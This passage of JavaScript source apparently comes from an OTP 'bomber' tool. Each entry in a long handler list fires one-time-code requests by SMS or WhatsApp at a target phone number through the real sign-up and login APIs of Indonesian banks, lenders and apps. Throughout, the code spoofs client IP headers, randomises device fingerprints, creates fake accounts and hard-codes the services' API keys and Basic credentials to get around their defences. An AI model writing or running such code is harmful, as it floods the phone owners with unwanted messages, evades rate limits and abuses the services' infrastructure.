                    const ua = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';

                    try {
                        await fetchApi(`https://www.bonusbelanja.com/api/auth/phonecheck?phone=${raw}`, {
                            headers: {
                                'User-Agent': ua,
                                'Accept': '*/*',
                                'Accept-Language': getRandomAcceptLanguage(),
                                'sec-ch-ua': '"Google Chrome";v="147", "Not.A/Brand";v="8", "Chromium";v="147"',
                                'sec-ch-ua-mobile': '?1',
                                'sec-ch-ua-platform': 'Android'
                            }
                        }, 915000);
                    } catch (e) {
                    }

                    return fetchApi('https://www.bonusbelanja.com/api/auth/registration/app', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                            'User-Agent': ua,
                            'Accept': '*/*',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'sec-ch-ua': '"Google Chrome";v="147", "Not.A/Brand";v="8", "Chromium";v="147"',
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': 'Android'
                        },
                        body: JSON.stringify({
                            phone: raw,
                            name: randomName,
                            agreeTnc: true,
                            agreeContact: true
                        })
                    }, 915000);
                }, (data, response) => response?.status === 200)
            },

            // METAPROPERTY
            {
                name: 'METAPROPERTY',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const randomName = ['Budi', 'Andi', 'Caca', 'Dedi', 'Eka', 'Fani', 'Gilang', 'Hana'][Math.floor(Math.random() * 8)];
                    const deviceFingerprint = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    try {
                        const csrfResp = await fetchApi('https://metaproperty.co.id/sanctum/csrf-cookie', {
                            headers: {
                                'User-Agent': profile.userAgent
                            }
                        }, 915000);
                        updateCookies(csrfResp);
                    } catch (e) {
                    }

                    return fetchApi('https://metaproperty.co.id/api/v1/guest-contact/otp/request', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'content-type': 'application/json',
                            'x-device-fingerprint': deviceFingerprint,
                            'User-Agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            name: randomName,
                            whatsapp: raw,
                            source: 'daftar_agent'
                        })
                    });
                }, (data) => data?.success === true)
            },

            // FDCDENTAL
            {
                name: 'FDCDENTAL',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);

                    const randomEmail = `user${Math.floor(Math.random() * 99999) + 1}@gmail.com`;

                    const addResp = await fetchApi('https://api-fdc.ibbr.info/api/accountTemps/add', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'content-type': 'application/json',
                            'User-Agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            username: randomEmail,
                            hp: raw
                        })
                    }, 115000);

                    const addData = await addResp.json();
                    const accountId = addData?.item?.id;

                    if (!accountId) return addResp;

                    return fetchApi(`https://api-fdc.ibbr.info/api/accountTemps/${accountId}/sendOTP`, {
                        headers: {
                            'User-Agent': profile.userAgent
                        }
                    }, 115000);
                }, (data, response) => response?.status === 200)
            },

            // BUKUAGEN
            {
                name: 'BUKUAGEN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    const payload = {
                        t: {
                            t: 10,
                            i: 0,
                            p: {
                                k: ['data'],
                                v: [{
                                    t: 10,
                                    i: 1,
                                    p: {
                                        k: ['phone', 'countryCode', 'method'],
                                        v: [
                                            { t: 1, s: raw },
                                            { t: 1, s: '+62' },
                                            { t: 1, s: 'WA' }
                                        ],
                                        s: 3
                                    },
                                    o: 0
                                }],
                                s: 1
                            },
                            o: 0
                        },
                        f: 31,
                        m: []
                    };

                    return fetchApi('https://order.bukuagen.com/buku-web/_serverFn/39d9a42e1f6e18a01c631d6aaeed047b0b8e30f3c6f0e15e3e66eecb5d66c2be?createServerFn', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                            'Accept': 'application/x-ndjson, application/json',
                            'User-Agent': 'Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36'
                        },
                        body: JSON.stringify(payload)
                    });
                }, (data, response) => response?.status === 200)
            },

            // YESDOK
            {
                name: 'YESDOK',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const randomEmail = `user${Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('')}${Date.now()}@gmail.com`;

                    const regResp = await fetchApi('https://yesdok.com/api/4.0/patient/register', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'content-type': 'application/json',
                            'devicetype': 'web',
                            'webversion': '2',
                            'User-Agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            Firstname: 'User',
                            Lastname: 'Test',
                            Email: randomEmail,
                            Phone: `+${raw}`,
                            AcceptTnc: true,
                            ReferralCode: '',
                            Type: 'NORMAL'
                        })
                    }, 175000);

                    const regData = await regResp.json();
                    const token = regData?.Data?.AccessToken || regData?.AccessToken;

                    if (token) {
                        const verifyUrl = `https://new.yesdok.com/id/verification?token=${token}&u=${randomEmail}&p=%2B${raw}&callback_url=%2Fid`;
                        try {
                            await fetchApi(verifyUrl, {
                                headers: {
                                    'User-Agent': profile.userAgent
                                }
                            }, 115000);
                        } catch (e) {
                        }
                    }

                    return new Response(JSON.stringify({ success: true }), { status: 200 });
                }, () => true)
            },

            // VIAVEDA
            {
                name: 'VIAVEDA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    const authKey = 'O93BGKirr8d69Mb45fjo83En3FtaHtPIzD4eUjv5pkMg2iNjyrpUMGzybJIJpzbd5bbrut8U7usupy7Mtf4';
                    const url = `https://prod.viaveda.in/customer/62-IDN/${raw}/WHATSAPP/?device_type=WEBSITE`;

                    return fetchApi(url, {
                        method: 'GET',
                        headers: {
                            'accept': '*/*',
                            'api-version': '1.1.1',
                            'auth-key': authKey,
                            'User-Agent': profile.userAgent
                        }
                    });
                }, (data) => data?.success === true)
            },

            // PINJAMIN
            {
                name: 'PINJAMIN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    const signData = `1&${raw}`;
                    const sign = require('crypto').createHash('md5').update(signData).digest('hex');

                    return fetchApi('https://api.pinjamin.com/ina/util/verify-code', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'content-type': 'application/json;charset=UTF-8',
                            'x-channel': 'Pinjamwinwin',
                            'x-applicationId': 'com.pinjamwinwin',
                            'User-Agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            sign: sign,
                            phone: raw,
                            type: 1
                        })
                    });
                }, (data) => data?.code === 0)
            },

            // GULFMARKET
            {
                name: 'GULFMARKET',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    const randomName = `user${Array.from({length: 6}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('')}`;

                    const url = `https://gulfmarket.in/login.php?custname=${randomName}&countrycode=62&mobilenumber=${raw}&step=2&remember=remember`;

                    return fetchApi(url, {
                        method: 'POST',
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://gulfmarket.in',
                            'User-Agent': profile.userAgent
                        },
                        body: new URLSearchParams({
                            mobilenumber: raw,
                            stepup: '3'
                        }).toString(),
                        redirect: 'manual'
                    });
                }, (data, response) => response?.status === 200 || response?.status === 302)
            },

            // AAKAR
            {
                name: 'AAKAR',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '+' + raw;
                    else if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else raw = '+62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://aakarvisitors.com/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'none',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    const csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    const csrfToken = csrfMatch ? csrfMatch[1] : null;

                    const headers = {
                        'accept': 'application/json',
                        'accept-language': getRandomAcceptLanguage(),
                        'content-type': 'application/json',
                        'origin': 'https://aakarvisitors.com',
                        'referer': 'https://aakarvisitors.com/',
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform,
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-site',
                        'user-agent': profile.userAgent,
                        'cookie': cookieJar
                    };
                    if (csrfToken) headers['x-csrf-token'] = csrfToken;

                    return fetchApi('https://api.aakarvisitors.com/api/v1/auth/send-whatsapp-otp', {
                        method: 'POST',
                        headers,
                        body: JSON.stringify({
                            phoneNumber: raw,
                            exhibitionId: '019f5057-07f8-794b-aa3b-6f8fe1f3a40c'
                        })
                    });
                }, (data) => data?.success === true)
            },

            // UANGME
            {
                name: 'UANGME',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    const randomIP = () => `${Math.floor(Math.random()*255)+1}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}`;
                    const randomXFF = () => {
                        const count = Math.floor(Math.random() * 3) + 1;
                        const ips = [];
                        for (let i = 0; i < count; i++) ips.push(randomIP());
                        return ips.join(', ');
                    };

                    const spoofIP = randomIP();
                    const xff = randomXFF();

                    const brands = ['samsung', 'xiaomi', 'oppo', 'vivo', 'realme', 'google', 'oneplus', 'huawei'];
                    const models = ['SM-G998B', 'M2006C3MG', 'CPH2025', 'V2045', 'RMX2020', 'Pixel 5', 'OnePlus 9', 'M2012K11AG'];
                    const brand = brands[Math.floor(Math.random() * brands.length)];
                    const model = models[Math.floor(Math.random() * models.length)];
                    const androidId = Array.from({length: 16}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const gaid = Array.from({length: 36}, () => '0123456789abcdef-'[Math.floor(Math.random() * 17)]).join('');
                    const fcmRegId = Array.from({length: 150}, () => '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz-_'[Math.floor(Math.random() * 64)]).join('');
                    const dfp = Array.from({length: 32}, () => '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 62)]).join('');
                    const aid = Array.from({length: 16}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const timestamp = Date.now();

                    return fetchApi(`https://api.uangme.com/api/v2/sms_code?phone=${raw}&scene_type=login&send_type=wp`, {
                        method: 'GET',
                        headers: {
                            'Host': 'api.uangme.com',
                            'country': String(Math.floor(Math.random() * 200) + 300),
                            'os': '1',
                            'app_version': '400003',
                            'ns': Math.random() > 0.5 ? 'wifi' : 'mobile',
                            'gaid': gaid,
                            'tz': 'Asia%2FJakarta',
                            'fcm_reg_id': fcmRegId,
                            'version': '29',
                            'dfp': dfp,
                            'v': '1',
                            'lan': 'in_ID',
                            'model': model,
                            'android_id': androidId,
                            'brand': brand,
                            'aid': aid,
                            'timestamp': String(timestamp),
                            'User-Agent': 'okhttp/3.12.1',
                            'X-Forwarded-For': xff,
                            'X-Real-IP': spoofIP,
                            'X-Client-IP': spoofIP,
                            'CF-Connecting-IP': spoofIP,
                            'True-Client-IP': spoofIP,
                            'X-Originating-IP': spoofIP,
                            'X-Remote-IP': spoofIP,
                            'X-Remote-Addr': spoofIP
                        }
                    });
                }, (data) => data?.code === '200')
            },

            // PLATARAN
            {
                name: 'PLATARAN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const phoneWithout62 = raw.startsWith('62') ? raw.substring(2) : raw;
                    const phoneWithPlus = '+' + raw;
                    const apiKey = '5MHCvUGeha2WjB8ftcaMRqDPnKPq0IFU';
                    const ua = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';

                    const checkResp = await fetchApi('https://plataran-api.member.design/whitelists/v1/web/checkPhoneNumber', {
                        method: 'POST',
                        headers: {
                            'mid-api-key': apiKey,
                            'content-type': 'application/json;charset=UTF-8',
                            'User-Agent': ua
                        },
                        body: JSON.stringify({
                            phoneCode: '62',
                            phoneNumber: phoneWithout62
                        })
                    });
                    const checkData = await checkResp.json();
                    if (checkData?.status !== true) return checkResp;

                    return fetchApi('https://plataran-api.member.design/notifications/v1/sms/otp', {
                        method: 'POST',
                        headers: {
                            'mid-api-key': apiKey,
                            'content-type': 'application/json;charset=UTF-8',
                            'User-Agent': ua
                        },
                        body: JSON.stringify({
                            phone: phoneWithPlus,
                            channel: 'WHATSAPP'
                        })
                    });
                }, (data) => data?.status === true)
            },

            // JOGJAKITA
            {
                name: 'JOGJAKITA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const uaList = [
                        'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 12; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.111 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 14; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.230 Mobile Safari/537.36'
                    ];
                    const randomUa = uaList[Math.floor(Math.random() * uaList.length)];

                    const tokenResp = await fetchApi('https://aci-user.bmsecure.id/oauth/token', {
                        method: 'POST',
                        headers: {
                            'Authorization': 'Basic OGVjMzFmODctOTYxYS00NTFmLThhOTUtNTBlMjJlZGQ2NTUyOjdlM2Y1YTdlLTViODYtNGUxNy04ODA0LWQ3NzgyNjRhZWEyZQ==',
                            'Content-Type': 'application/x-www-form-urlencoded',
                            'User-Agent': randomUa
                        },
                        body: 'grant_type=client_credentials&uuid=00000000-0000-0000-0000-000000000000&id_user=0&id_kota=0&location=0.0%2C0.0&via=jogjakita_user&version_code=521&version_name=6.12.1'
                    });
                    const tokenData = await tokenResp.json();
                    const authToken = tokenData?.access_token;
                    if (!authToken) throw new Error('No access token');

                    const codex = (length) => Array.from({ length }, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');

                    return fetchApi('https://aci-user.bmsecure.id/v2/user/signin-otp/wa/send', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json; charset=UTF-8',
                            'Authorization': `Bearer ${authToken}`,
                            'User-Agent': randomUa
                        },
                        body: JSON.stringify({
                            phone_user: raw,
                            primary_credential: {
                                device_id: '',
                                fcm_token: '',
                                id_kota: 0,
                                id_user: 0,
                                location: '0.0,0.0',
                                uuid: '',
                                version_code: '521',
                                version_name: '6.12.1',
                                via: 'jogjakita_user'
                            },
                            uuid: `00000000-4c22-250d-3006-9a465f072739${codex(8)}`,
                            version_code: '521',
                            version_name: '6.12.1',
                            via: 'jogjakita_user'
                        })
                    });
                }, (data) => String(data?.rc) === '200')
            },

            // KREDIT PINTAR V3
            {
                name: 'KREDIT PINTAR V3',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (raw.startsWith('628')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const advUuid = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });

                    return fetchApi('https://h.kreditpintar.com/api/auth/send-code?channel=H5&lang=id', {
                        method: 'POST',
                        headers: {
                            'Host': 'h.kreditpintar.com',
                            'Connection': 'keep-alive',
                            'sec-ch-ua': '"Google Chrome";v="147", "Not.A/Brand";v="8", "Chromium";v="147"',
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': 'Android',
                            'DNT': '1',
                            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
                            'Accept': 'application/json, text/plain, */*',
                            'Content-Type': 'application/json',
                            'Origin': 'https://h.kreditpintar.com',
                            'Referer': `https://h.kreditpintar.com/H5/code-step?m=${raw}`,
                            'Sec-Fetch-Site': 'same-origin',
                            'Sec-Fetch-Mode': 'cors',
                            'Sec-Fetch-Dest': 'empty',
                            'Accept-Encoding': 'gzip, deflate, br',
                            'Accept-Language': 'id',
                            'x-adv-uuid': advUuid,
                            'x-app-version': 'APPVERSION_NAME (9999)',
                            'x-os-type': 'WEB',
                            'x-user-agent': `Pintar-ID-Cash (WebAndroid; ; ; id) uuid/${advUuid} version/0.1.0`
                        },
                        body: JSON.stringify({
                            mobileNumber: raw,
                            type: 'SMS'
                        })
                    });
                }, (data, response) => response?.status === 200 && data?.batchNo !== undefined)
            },

            // BANK RAYA
            {
                name: 'BANK RAYA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const formattedPhone = '+' + raw;

                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    try {
                        const eventResp = await fetchApi('https://bukatabungan.bankraya.co.id/api/webview/v4/opening-account/event-tracker', {
                            method: 'POST',
                            headers: {
                                'accept': 'application/json, text/plain, */*',
                                'content-type': 'application/json',
                                'user-agent': 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36'
                            },
                            body: JSON.stringify({
                                unique_cust_id: formattedPhone,
                                title: 'SEND OTP',
                                environment: 'production',
                                url: 'https://bukatabungan.bankraya.co.id/onboarding',
                                release_version: '1.1.0',
                                browser_information: 'Mobile Chrome 107.0.0.0',
                                timestamp: new Date().toISOString().replace('T', ' ').slice(0, 19) + '.000Z',
                                device_info: 'M2006C3MG, Xiaomi',
                                os_version: 'Android, 10'
                            })
                        });
                        updateCookies(eventResp);
                    } catch (e) {
                    }

                    return fetchApi('https://bukatabungan.bankraya.co.id/api/webview/v4/opening-account/microsite/send-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'content-type': 'application/json',
                            'authorization': 'Bearer null',
                            'user-agent': 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            mobileNo: formattedPhone
                        })
                    });
                }, (data, response) => {
                    if (response?.status === 200 || response?.status === 201) return true;
                    return false;
                })
            },

            // BYUID
            {
                name: 'BYUID',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const uaList = [
                        'Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.6045.163 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 12; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.5993.111 Mobile Safari/537.36'
                    ];
                    const randomUa = uaList[Math.floor(Math.random() * uaList.length)];

                    return fetchApi('https://pidaw-app.cx.byu.id/api/v3/user-service/v6/id/en-US/WEB/signin/otp', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                            'Accept': 'application/json',
                            'Origin': 'https://pidaw-webfront.cx.byu.id',
                            'Referer': 'https://pidaw-webfront.cx.byu.id/',
                            'User-Agent': randomUa,
                            'X-DeviceId': '1776946141116192873028'
                        },
                        body: JSON.stringify({
                            identifier: raw,
                            channel: 'web'
                        })
                    });
                }, (data, response) => response?.status === 200)
            },

            // SKUL
            {
                name: 'SKUL',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    return fetchApi('https://api2.skul.id/v2/otp/request', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'authorization': 'Bearer undefined',
                            'content-type': 'application/json',
                            'sec-ch-ua': '"Not A(Brand";v="99", "Android WebView";v="147", "Chromium";v="147"',
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': '"Android"',
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': 'Mozilla/5.0 (Linux; Android 14; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36'
                        },
                        body: JSON.stringify({
                            phone: raw,
                            type: 'register',
                            channel: 'sms',
                            stakeholder: 'student'
                        })
                    });
                }, (data, response) => {
                    if (response?.status === 200) return true;
                    if (data?.data?.auth_id) return true;
                    if (data?.success === true || data?.status === 'success') return true;
                    if (data?.data?.message && data.data.message.toLowerCase().includes('success')) return true;
                    return false;
                })
            },

            // SINGA
            {
                name: 'SINGA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const devices = [
                        { model: 'SM-S928B', userAgent: 'Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36' },
                        { model: 'SM-S918B', userAgent: 'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36' },
                        { model: 'Pixel 8 Pro', userAgent: 'Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36' },
                        { model: 'Xiaomi 14 Ultra', userAgent: 'Mozilla/5.0 (Linux; Android 14; Xiaomi 14 Ultra) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36' },
                        { model: 'OnePlus 12', userAgent: 'Mozilla/5.0 (Linux; Android 14; OnePlus 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36' }
                    ];
                    const device = devices[Math.floor(Math.random() * devices.length)];

                    return fetchApi(`https://api102.singa.id/new/login/sendWaOtp?versionName=2.4.7&versionCode=153&model=${device.model}&systemVersion=16&platform=android&appsflyer_id=`, {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json; charset=utf-8',
                            'User-Agent': device.userAgent
                        },
                        body: JSON.stringify({
                            mobile_phone: raw,
                            type: 'mobile',
                            is_switchable: 1
                        })
                    });
                }, (data) => {
                    if (data?.msg === 'Success') return true;
                    if (data?.code === 200006 && data?.msg?.toLowerCase().includes('batas maksimal limit')) return true;
                    return false;
                })
            },

            // SPEEDCASH
            // {
            //     name: 'SPEEDCASH',
            //     handler: createApiHandler(async () => {
            //         const auth = await fetchApi("https://sofia.bmsecure.id/central-api/oauth/token", {
            //             method: 'POST',
            //             headers: {
            //                 'Content-Type': 'application/x-www-form-urlencoded',
            //                 'Authorization': 'Basic NGFiYmZkNWQtZGNkYS00OTZlLWJiNjEtYWMzNzc1MTdjMGJmOjNjNjZmNTZiLWQwYWItNDlmMC04NTc1LTY1Njg1NjAyZTI5Yg==',
            //                 'User-Agent': profile.userAgent
            //             },
            //             body: 'grant_type=client_credentials'
            //         });
            //         if (!auth.ok) throw new Error(`Auth failed: ${auth.status}`);
            //         const authData = await auth.json();
            //         if (!authData.access_token) throw new Error('No access token');

            //         const random8 = generateRandom(8);
            //         const uuid = `00000000-4c22-250d-ffff-ffff${random8}`;
            //         return fetchApi("https://sofia.bmsecure.id/central-api/sc-api/otp/generate", {
            //             method: 'POST',
            //             headers: {
            //                 'Content-Type': 'application/json',
            //                 'Authorization': `Bearer ${authData.access_token}`,
            //                 'User-Agent': profile.userAgent
            //             },
            //             body: JSON.stringify({
            //                 version_name: "6.2.1 (428)",
            //                 phone: cleanPhone,
            //                 appid: "SPEEDCASH",
            //                 version_code: 428,
            //                 location: "0,0",
            //                 state: "REGISTER",
            //                 type: "WA",
            //                 app_id: "SPEEDCASH",
            //                 uuid: uuid,
            //                 via: "BB ANDROID"
            //             })
            //         });
            //     })
            // },

            // PAPER.ID
            {
                name: 'PAPER.ID',
                handler: createApiHandler(async () => {
                    const profile = getRandomProfile('desktop');
                    const v = profile.userAgent.match(/Chrome\/([\d.]+)/)?.[1] || '147.0.0.0';

                    return fetchApi('https://register.paper.id/api/v1/auth/register/send-otp', {
                        method: 'POST',
                        headers: {
                            'User-Agent': profile.userAgent,
                            'Accept': 'application/json, text/plain, */*',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'x-paper-user-agent': `Jupiter/7.10.13 desktop (windows) Chrome ${v}`,
                            'Content-Type': 'application/json',
                            'Origin': 'https://www.paper.id',
                            'Referer': 'https://www.paper.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                        },
                        body: JSON.stringify({
                            phone: cleanPhone,
                            method: 'whatsapp',
                            registered_by: 'web'
                        })
                    });
                })
            },

            // SATUKERJA.ID
            // {
            //     name: 'SATUKERJA.ID',
            //     handler: createApiHandler(async () => {
            //         const profile = getRandomProfile('desktop');
            //         return fetchApi('https://new-backend.satukerja.id/api/otp/send-otp', {
            //             method: 'POST',
            //             headers: {
            //                 'User-Agent': profile.userAgent,
            //                 'Accept': '*/*',
            //                 'Accept-Language': getRandomAcceptLanguage(),
            //                 'Content-Type': 'application/json',
            //                 'Origin': 'https://satukerja.id',
            //                 'Referer': 'https://satukerja.id/',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?0',
            //                 'sec-ch-ua-platform': `"${['Windows', 'macOS', 'Linux'][Math.floor(Math.random() * 3)]}"`,
            //             },
            //             body: JSON.stringify({ phone: cleanPhone })
            //         });
            //     })
            // },

            // SMARTLINK
            {
                name: 'SMARTLINK',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;
